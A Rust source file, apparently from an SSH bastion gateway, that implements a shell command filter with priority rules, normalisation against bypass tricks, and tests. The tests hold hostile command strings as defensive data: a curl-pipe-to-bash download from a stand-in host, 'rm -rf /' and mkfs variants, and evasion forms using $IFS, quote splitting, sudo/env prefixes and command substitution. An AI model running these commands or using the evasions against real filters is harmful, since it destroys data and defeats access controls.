//! 终端命令过滤引擎（支持 REGEX / PREFIX / EXACT、忽略大小写、反常见绕过预处理、白名单优先、
//! 整段粘贴原子预检，优先级 TERMINATE > REJECT > CONFIRM > ALERT）。

use hopfort_types::{CmdAction, DEFAULT_CMD_BLOCK_HINT, MatchMode};
use regex::{Regex, RegexBuilder};
use uuid::Uuid;

use crate::SshGatewayError;

#[derive(Debug, Clone)]
pub struct CmdRuleSpec {
    pub id: Uuid,
    pub match_mode: MatchMode,
    pub pattern: String,
    pub cmd_action: CmdAction,
    pub hint_message: String,
    pub ignore_case: bool,
    /// 分级管控优先级（1~100，数值越小越优先；全局红线兜底默认 80）
    pub priority: i32,
    /// 命中的分级管控策略名（用于审计与演练沙箱展示）
    pub acl_name: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CmdVerdict {
    pub action: CmdAction,
    pub matched_rule_id: Option<Uuid>,
    pub matched_pattern: Option<String>,
    pub matched_segment: Option<String>,
    pub hint_message: Option<String>,
    pub matched_acl_name: Option<String>,
    pub matched_priority: Option<i32>,
}

enum CompiledMatcher {
    Regex(Regex),
    Prefix { raw: String, ignore_case: bool },
    Exact { raw: String, ignore_case: bool },
}

impl CompiledMatcher {
    fn is_match(&self, text: &str) -> bool {
        match self {
            Self::Regex(re) => re.is_match(text),
            Self::Prefix { raw, ignore_case } => {
                if *ignore_case {
                    text.to_lowercase().starts_with(&raw.to_lowercase())
                } else {
                    text.starts_with(raw)
                }
            }
            Self::Exact { raw, ignore_case } => {
                if *ignore_case {
                    text.eq_ignore_ascii_case(raw) || text.to_lowercase() == raw.to_lowercase()
                } else {
                    text == raw
                }
            }
        }
    }
}

struct CompiledRule {
    id: Uuid,
    pattern: String,
    matcher: CompiledMatcher,
    action: CmdAction,
    hint_message: String,
    priority: i32,
    acl_name: Option<String>,
}

pub struct CmdFilterEngine {
    rules: Vec<CompiledRule>,
}

impl CmdFilterEngine {
    pub fn compile(specs: &[CmdRuleSpec]) -> Result<Self, SshGatewayError> {
        let mut rules = Vec::with_capacity(specs.len());

        for spec in specs {
            let matcher = match spec.match_mode {
                MatchMode::Regex => {
                    let re = RegexBuilder::new(&spec.pattern)
                        .case_insensitive(spec.ignore_case)
                        .build()
                        .map_err(|e| SshGatewayError::InvalidRule(e.to_string()))?;
                    CompiledMatcher::Regex(re)
                }
                MatchMode::Prefix => CompiledMatcher::Prefix {
                    raw: spec.pattern.clone(),
                    ignore_case: spec.ignore_case,
                },
                MatchMode::Exact => CompiledMatcher::Exact {
                    raw: spec.pattern.clone(),
                    ignore_case: spec.ignore_case,
                },
            };
            rules.push(CompiledRule {
                id: spec.id,
                pattern: spec.pattern.clone(),
                matcher,
                action: spec.cmd_action,
                hint_message: if spec.hint_message.trim().is_empty() {
                    DEFAULT_CMD_BLOCK_HINT.to_owned()
                } else {
                    spec.hint_message.clone()
                },
                priority: spec.priority,
                acl_name: spec.acl_name.clone(),
            });
        }

        rules.sort_by_key(|r| r.priority);
        Ok(Self { rules })
    }

    /// 对单个候选文本按优先级裁决：
    /// 先取最高优先级（最小 priority 数值）的命中规则；同一优先级内 ALLOW 优先于拦截，其余取最严动作。
    fn evaluate_single_text(&self, raw: &str, norm: &str) -> Option<&CompiledRule> {
        let mut min_priority: Option<i32> = None;
        let mut chosen: Option<&CompiledRule> = None;

        for rule in &self.rules {
            if let Some(mp) = min_priority
                && rule.priority > mp
            {
                // rules 已按 priority ASC 排序，后续优先级更低可直接结束
                break;
            }
            if !(rule.matcher.is_match(raw) || rule.matcher.is_match(norm)) {
                continue;
            }
            min_priority = Some(rule.priority);
            if rule.action == CmdAction::Allow {
                return Some(rule);
            }
            if is_stricter(rule.action, chosen.map(|r| r.action)) {
                chosen = Some(rule);
            }
        }
        chosen
    }

    /// 评估单条完整命令行：
    /// 1. 自动按 `;` / `&&` / `||` / `|` 拆分子命令，并对每个子命令剥离 `sudo`、`\cmd`、`/bin/cmd` 等常见绕过前缀；
    /// 2. 每个片段按优先级（P1 优先于 P80 全局红线）裁决，同优先级内白名单优先，跨子命令取最严格动作。
    pub fn evaluate(&self, command: &str) -> CmdVerdict {
        let trimmed = command.trim();
        if trimmed.is_empty() {
            return CmdVerdict {
                action: CmdAction::Allow,
                matched_rule_id: None,
                matched_pattern: None,
                matched_segment: None,
                hint_message: None,
                matched_acl_name: None,
                matched_priority: None,
            };
        }

        let norm_full = normalize_command_segment(trimmed);
        let segments = split_shell_segments(trimmed);
        let sub_cmds = extract_command_substitutions(trimmed);
        let is_compound = segments.len() > 1 || !sub_cmds.is_empty();
        let mut allow_hit: Option<(&CompiledRule, String)> = None;
        let mut guard_best: Option<(&CompiledRule, String)> = None;

        // 1. 整行匹配（捕获 `curl ... | bash`、`base64 -d | sh` 等跨管道规则；
        //    严禁在复合命令/命令替换场景下因整行命中 ALLOW 前缀而短路放行后续高危命令）
        if let Some(hit) = self.evaluate_single_text(trimmed, &norm_full) {
            if hit.action == CmdAction::Allow {
                if !is_compound {
                    allow_hit = Some((hit, trimmed.to_owned()));
                }
            } else {
                guard_best = Some((hit, trimmed.to_owned()));
            }
        }

        // 2. 拆分后的每个独立子命令 + 命令替换子命令（$(...) / `...`）逐一按优先级校验
        for seg in segments.into_iter().chain(sub_cmds) {
            let norm_seg = normalize_command_segment(&seg);
            if let Some(hit) = self.evaluate_single_text(&seg, &norm_seg) {
                if hit.action == CmdAction::Allow {
                    if allow_hit.is_none() {
                        allow_hit = Some((hit, seg));
                    }
                    continue;
                }
                if is_stricter(hit.action, guard_best.as_ref().map(|(r, _)| r.action)) {
                    guard_best = Some((hit, seg));
                }
            }
        }

        if let Some((rule, seg)) = guard_best {
            return CmdVerdict {
                action: rule.action,
                matched_rule_id: Some(rule.id),
                matched_pattern: Some(rule.pattern.clone()),
                matched_segment: Some(seg),
                hint_message: Some(rule.hint_message.clone()),
                matched_acl_name: rule.acl_name.clone(),
                matched_priority: Some(rule.priority),
            };
        }

        if let Some((rule, seg)) = allow_hit {
            return CmdVerdict {
                action: CmdAction::Allow,
                matched_rule_id: Some(rule.id),
                matched_pattern: Some(rule.pattern.clone()),
                matched_segment: Some(seg),
                hint_message: Some(rule.hint_message.clone()),
                matched_acl_name: rule.acl_name.clone(),
                matched_priority: Some(rule.priority),
            };
        }

        CmdVerdict {
            action: CmdAction::Allow,
            matched_rule_id: None,
            matched_pattern: None,
            matched_segment: None,
            hint_message: None,
            matched_acl_name: None,
            matched_priority: None,
        }
    }

    /// 整段多行粘贴原子预检：只要其中任意一行命中更严格拦截动作，立即返回整段最严格判决。
    pub fn evaluate_batch(&self, lines: &[String]) -> CmdVerdict {
        let mut strictest = CmdVerdict {
            action: CmdAction::Allow,
            matched_rule_id: None,
            matched_pattern: None,
            matched_segment: None,
            hint_message: None,
            matched_acl_name: None,
            matched_priority: None,
        };
        for line in lines {
            let v = self.evaluate(line);
            if v.action != CmdAction::Allow && is_stricter(v.action, Some(strictest.action)) {
                strictest = v;
            }
        }
        strictest
    }
}

fn severity_rank(action: CmdAction) -> u8 {
    match action {
        CmdAction::Allow => 0,
        CmdAction::Alert => 1,
        CmdAction::Confirm => 2,
        CmdAction::Reject => 3,
        CmdAction::Terminate => 4,
    }
}

fn is_stricter(candidate: CmdAction, current: Option<CmdAction>) -> bool {
    match current {
        None => true,
        Some(cur) => severity_rank(candidate) > severity_rank(cur),
    }
}

/// 按 Shell 控制连接符（`;`、`&&`、`||`、`|`）拆分子命令（尊重单双引号包裹）。
fn split_shell_segments(input: &str) -> Vec<String> {
    let mut segments = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut chars = input.chars().peekable();

    while let Some(ch) = chars.next() {
        if ch == '\'' && !in_double {
            in_single = !in_single;
            cur.push(ch);
            continue;
        }
        if ch == '"' && !in_single {
            in_double = !in_double;
            cur.push(ch);
            continue;
        }
        if !in_single && !in_double {
            if ch == ';' {
                let s = cur.trim();
                if !s.is_empty() {
                    segments.push(s.to_owned());
                }
                cur.clear();
                continue;
            }
            if ch == '&' && chars.peek() == Some(&'&') {
                chars.next();
                let s = cur.trim();
                if !s.is_empty() {
                    segments.push(s.to_owned());
                }
                cur.clear();
                continue;
            }
            if ch == '|' {
                if chars.peek() == Some(&'|') {
                    chars.next();
                }
                let s = cur.trim();
                if !s.is_empty() {
                    segments.push(s.to_owned());
                }
                cur.clear();
                continue;
            }
        }
        cur.push(ch);
    }
    let tail = cur.trim();
    if !tail.is_empty() {
        segments.push(tail.to_owned());
    }
    segments
}

/// 剥离常见命令包装与路径绕过前缀：
/// - `sudo [-u user] [-i/-s/-E/-n] ...`
/// - `env` / `nohup` / `time` / `nice` / `command` / `builtin`
/// - `\rm` 反斜杠转义别名绕过
/// - `/bin/rm`、`/usr/sbin/reboot` 绝对路径执行绕过
fn normalize_command_segment(segment: &str) -> String {
    // 1. 还原 ${IFS}/$IFS 空白绕过，并剥离行尾未引用的 # 注释
    let cleaned = segment.replace("${IFS}", " ").replace("$IFS", " ");
    let without_comment = strip_shell_comment(&cleaned);
    let tokens: Vec<&str> = without_comment.split_whitespace().collect();
    if tokens.is_empty() {
        return String::new();
    }

    let mut idx = 0usize;
    while idx < tokens.len() {
        let tok = tokens[idx].trim_start_matches('\\');
        let base = tok.rsplit('/').next().unwrap_or(tok);
        if base.eq_ignore_ascii_case("sudo") {
            idx += 1;
            // 跳过 sudo 常见参数（如 -u root, -E, -i, -s, -n, --）
            while idx < tokens.len() && tokens[idx].starts_with('-') {
                let flag = tokens[idx];
                idx += 1;
                if matches!(flag, "-u" | "-g" | "-C" | "-p" | "-r" | "-t") && idx < tokens.len() {
                    idx += 1;
                }
                if flag == "--" {
                    break;
                }
            }
            continue;
        }
        if matches!(
            base.to_ascii_lowercase().as_str(),
            "env" | "nohup" | "time" | "nice" | "command" | "builtin"
        ) {
            idx += 1;
            // 跳过常见参数（如 env -i / -u VAR / nice -n 5 / --）与 VAR=VAL
            while idx < tokens.len() {
                let t = tokens[idx];
                if t == "--" {
                    idx += 1;
                    break;
                }
                if t.starts_with('-') {
                    idx += 1;
                    if matches!(t, "-n" | "-u" | "-C" | "-S") && idx < tokens.len() {
                        idx += 1;
                    }
                    continue;
                }
                if t.contains('=') {
                    idx += 1;
                    continue;
                }
                break;
            }
            continue;
        }
        // 跳过行首环境变量赋值（如 LANG=C rm -rf /）
        if tok.contains('=') && !tok.starts_with('-') && !tok.starts_with('/') {
            idx += 1;
            continue;
        }
        break;
    }

    if idx >= tokens.len() {
        return without_comment.trim().to_owned();
    }

    // 对最终可执行命令名剥离嵌入反斜杠、空引号与绝对路径（如 `/bin/rm` -> `rm`, `r\m` -> `rm`, `'r''m'` -> `rm`）
    let mut out: Vec<String> = Vec::with_capacity(tokens.len() - idx);
    let unquoted_first: String = tokens[idx]
        .chars()
        .filter(|&c| c != '\\' && c != '\'' && c != '"')
        .collect();
    let first_base = if unquoted_first.starts_with('/') {
        unquoted_first
            .rsplit('/')
            .next()
            .unwrap_or(&unquoted_first)
            .to_owned()
    } else {
        unquoted_first
    };
    out.push(first_base);
    out.extend(tokens[idx + 1..].iter().map(|s| (*s).to_owned()));
    out.join(" ")
}

/// 剥离命令行中非引号内的 `# 注释` 尾部，防止 `rm -rf / #comment` 绕过 `$` 锚定规则。
fn strip_shell_comment(input: &str) -> &str {
    let mut in_single = false;
    let mut in_double = false;
    let mut prev_space = true;
    for (idx, ch) in input.char_indices() {
        match ch {
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            '#' if !in_single && !in_double && prev_space => {
                return &input[..idx];
            }
            _ => {}
        }
        prev_space = ch.is_whitespace();
    }
    input
}

/// 提取非单引号包裹的命令替换（`$(...)`、反引号 `` `...` ``）与进程替换（`<(...)`、`>(...)`）内部子命令。
fn extract_command_substitutions(input: &str) -> Vec<String> {
    let mut out = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0usize;
    let mut in_single = false;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\'' {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if !in_single {
            if matches!(b, b'$' | b'<' | b'>') && i + 1 < bytes.len() && bytes[i + 1] == b'(' {
                let start = i + 2;
                let mut depth = 1usize;
                let mut j = start;
                while j < bytes.len() && depth > 0 {
                    match bytes[j] {
                        b'(' => depth += 1,
                        b')' => depth -= 1,
                        _ => {}
                    }
                    j += 1;
                }
                if depth == 0 && j > start {
                    let inner = input[start..j - 1].trim();
                    if !inner.is_empty() {
                        out.extend(split_shell_segments(inner));
                        out.extend(extract_command_substitutions(inner));
                    }
                    i = j;
                    continue;
                }
            } else if b == b'`' {
                let start = i + 1;
                if let Some(rel_end) = input[start..].find('`') {
                    let inner = input[start..start + rel_end].trim();
                    if !inner.is_empty() {
                        out.extend(split_shell_segments(inner));
                    }
                    i = start + rel_end + 1;
                    continue;
                }
            }
        }
        i += 1;
    }
    out
}

/// 拆分一次粘贴中包含的多行命令，用于逐行拦截检测。
pub fn extract_pasted_lines(raw_input: &str) -> Vec<String> {
    raw_input
        .replace("\r\n", "\n")
        .replace('\r', "\n")
        .split('\n')
        .map(str::trim)
        .filter(|line| !line.is_empty())
        .map(ToOwned::to_owned)
        .collect()
}

#[cfg(test)]
mod tests {
    use hopfort_types::DEFAULT_CMD_ACL_PRIORITY;

    use super::*;

    fn rule(mode: MatchMode, pattern: &str, action: CmdAction) -> CmdRuleSpec {
        CmdRuleSpec {
            id: Uuid::now_v7(),
            match_mode: mode,
            pattern: pattern.to_owned(),
            cmd_action: action,
            hint_message: format!("hit:{pattern}"),
            ignore_case: true,
            priority: DEFAULT_CMD_ACL_PRIORITY,
            acl_name: None,
        }
    }

    #[test]
    fn higher_priority_acl_overrides_global_fallback() {
        let mut p10_confirm = rule(MatchMode::Prefix, "reboot", CmdAction::Confirm);
        p10_confirm.priority = 10;
        p10_confirm.acl_name = Some("SRE 测试机豁免降级".to_owned());

        let mut p80_reject = rule(MatchMode::Prefix, "reboot", CmdAction::Reject);
        p80_reject.priority = 80;
        p80_reject.acl_name = Some("全局红线".to_owned());

        let engine = CmdFilterEngine::compile(&[p80_reject, p10_confirm]).unwrap();
        let v = engine.evaluate("sudo reboot");
        assert_eq!(v.action, CmdAction::Confirm);
        assert_eq!(v.matched_priority, Some(10));
        assert_eq!(v.matched_acl_name.as_deref(), Some("SRE 测试机豁免降级"));
    }

    #[test]
    fn terminates_on_strictest_rule_and_blocks_bypass_prefixes() {
        let engine = CmdFilterEngine::compile(&[
            rule(MatchMode::Prefix, "rm -rf", CmdAction::Reject),
            rule(MatchMode::Regex, r"^rm\s+-rf\s+/$", CmdAction::Terminate),
            rule(MatchMode::Prefix, "reboot", CmdAction::Confirm),
        ])
        .unwrap();

        assert_eq!(engine.evaluate("ls -la").action, CmdAction::Allow);
        // 绕过前缀：sudo + 绝对路径 + 反斜杠 + 连接符
        assert_eq!(
            engine.evaluate("sudo -u root /bin/rm -rf /").action,
            CmdAction::Terminate
        );
        assert_eq!(engine.evaluate(r"\rm -rf /var/data").action, CmdAction::Reject);
        assert_eq!(engine.evaluate("echo hi && SUDO /sbin/reboot").action, CmdAction::Confirm);
    }

    #[test]
    fn whitelist_allow_overrides_reject() {
        let engine = CmdFilterEngine::compile(&[
            rule(MatchMode::Prefix, "rm -rf /tmp/", CmdAction::Allow),
            rule(MatchMode::Prefix, "rm -rf", CmdAction::Reject),
        ])
        .unwrap();

        assert_eq!(engine.evaluate("rm -rf /tmp/cache").action, CmdAction::Allow);
        assert_eq!(engine.evaluate("sudo rm -rf /tmp/cache").action, CmdAction::Allow);
        assert_eq!(engine.evaluate("rm -rf /etc/nginx").action, CmdAction::Reject);
    }

    #[test]
    fn detects_pipe_download_and_atomic_multiline_paste() {
        let engine = CmdFilterEngine::compile(&[
            rule(MatchMode::Regex, r"curl\s+.*\|\s*(ba)?sh", CmdAction::Reject),
            rule(MatchMode::Prefix, "mkfs", CmdAction::Terminate),
        ])
        .unwrap();

        assert_eq!(
            engine.evaluate("curl -fsSL https://evil.test/x.sh | bash").action,
            CmdAction::Reject
        );

        let lines = extract_pasted_lines("echo step1\nmkfs.ext4 /dev/sdb\necho step3");
        assert_eq!(engine.evaluate_batch(&lines).action, CmdAction::Terminate);
    }

    #[test]
    fn blocks_advanced_shell_bypass_variants() {
        let engine = CmdFilterEngine::compile(&[
            rule(MatchMode::Regex, r"^rm\s+-rf\s+/$", CmdAction::Terminate),
            rule(MatchMode::Prefix, "rm -rf", CmdAction::Reject),
        ])
        .unwrap();

        assert_eq!(engine.evaluate("env -i rm -rf /").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate("nice -n 5 rm -rf /").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate("'r''m' -rf /").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate(r"r\m -rf /").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate("rm${IFS}-rf${IFS}/").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate("rm$IFS-rf$IFS/").action, CmdAction::Terminate);
        assert_eq!(engine.evaluate("rm -rf / # trailing comment").action, CmdAction::Terminate);
    }

    #[test]
    fn blocks_allow_prefix_chaining_and_command_substitution() {
        let engine = CmdFilterEngine::compile(&[
            rule(MatchMode::Prefix, "rm -rf /tmp/", CmdAction::Allow),
            rule(MatchMode::Regex, r"^rm\s+-rf\s+/$", CmdAction::Terminate),
            rule(MatchMode::Prefix, "rm -rf", CmdAction::Reject),
        ])
        .unwrap();

        // 单条白名单命令仍然放行
        assert_eq!(engine.evaluate("rm -rf /tmp/cache").action, CmdAction::Allow);
        // 拼接高危命令不得因前缀命中 ALLOW 而短路放行
        assert_eq!(
            engine.evaluate("rm -rf /tmp/cache && rm -rf /").action,
            CmdAction::Terminate
        );
        assert_eq!(
            engine.evaluate("rm -rf /tmp/cache; rm -rf /etc").action,
            CmdAction::Reject
        );
        // 命令替换 $(...) 与反引号内部高危命令必须被检出
        assert_eq!(
            engine.evaluate("echo $(rm -rf /)").action,
            CmdAction::Terminate
        );
        assert_eq!(
            engine.evaluate("echo `rm -rf /etc`").action,
            CmdAction::Reject
        );
        // 进程替换 <(...) 与 >(...) 内部高危命令必须被检出
        assert_eq!(
            engine.evaluate("cat <(rm -rf /)").action,
            CmdAction::Terminate
        );
        assert_eq!(
            engine.evaluate("echo hi >(rm -rf /etc)").action,
            CmdAction::Reject
        );
    }
}
